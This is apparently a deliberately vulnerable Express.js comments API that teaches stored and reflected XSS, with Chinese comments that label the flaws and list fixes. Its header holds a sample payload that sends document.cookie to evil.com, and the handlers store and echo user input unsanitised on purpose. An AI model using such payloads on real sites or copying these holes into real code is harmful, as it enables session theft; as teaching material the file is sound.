const express = require('express');
const router = express.Router();

/**
 * ============================================
 * STORED XSS (跨站腳本攻擊) 漏洞示範
 * ============================================
 * 
 * 【漏洞說明】
 * 此端點接受用戶輸入並直接儲存到資料庫，之後原樣返回給前端顯示。
 * 由於沒有對輸入進行過濾或編碼，攻擊者可以注入惡意 JavaScript。
 * 
 * 【攻擊範例】
 * 留言內容: <script>alert('XSS')</script>
 * 或更危險的: <script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>
 * 
 * 【修復方式】
 * 1. 輸入過濾：使用 DOMPurify 等函式庫清理 HTML
 * 2. 輸出編碼：將 < > & " ' 轉換為 HTML entities
 * 3. CSP Header：設定 Content-Security-Policy 阻擋 inline script
 * 
 * 範例 (使用 escape-html):
 * const escapeHtml = require('escape-html');
 * const safeContent = escapeHtml(content);
 */

// GET /api/comments - 取得所有留言
router.get('/', async (req, res) => {
    try {
        const db = req.app.locals.db;
        const [rows] = await db.query(
            'SELECT * FROM comments ORDER BY created_at DESC'
        );

        // ⚠️ 漏洞代碼：直接返回未處理的用戶輸入
        // VULNERABLE: Returning unsanitized user content
        res.json({ success: true, comments: rows });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

// POST /api/comments - 新增留言
router.post('/', async (req, res) => {
    try {
        const { username, content } = req.body;
        const db = req.app.locals.db;

        if (!username || !content) {
            return res.status(400).json({
                success: false,
                message: 'Username and content are required'
            });
        }

        // ⚠️ 漏洞代碼：直接儲存未過濾的用戶輸入
        // VULNERABLE: Storing unsanitized user input
        const [result] = await db.execute(
            'INSERT INTO comments (username, content) VALUES (?, ?)',
            [username, content]  // 雖然用了參數化防 SQLi，但沒防 XSS
        );

        console.log('[XSS] Stored comment:', { username, content });

        res.json({
            success: true,
            message: 'Comment added successfully!',
            comment: {
                id: result.insertId,
                username,
                content  // ⚠️ 漏洞：返回未編碼的內容
            }
        });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

// GET /api/comments/search - 搜尋留言 (Reflected XSS)
router.get('/search', async (req, res) => {
    try {
        const { q } = req.query;
        const db = req.app.locals.db;

        const [rows] = await db.execute(
            'SELECT * FROM comments WHERE content LIKE ?',
            [`%${q}%`]
        );

        // ⚠️ 漏洞代碼：搜尋關鍵字直接回顯
        // VULNERABLE: Reflecting search query in response
        res.json({
            success: true,
            searchQuery: q,  // ⚠️ Reflected XSS risk if rendered in HTML
            results: rows
        });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

module.exports = router;
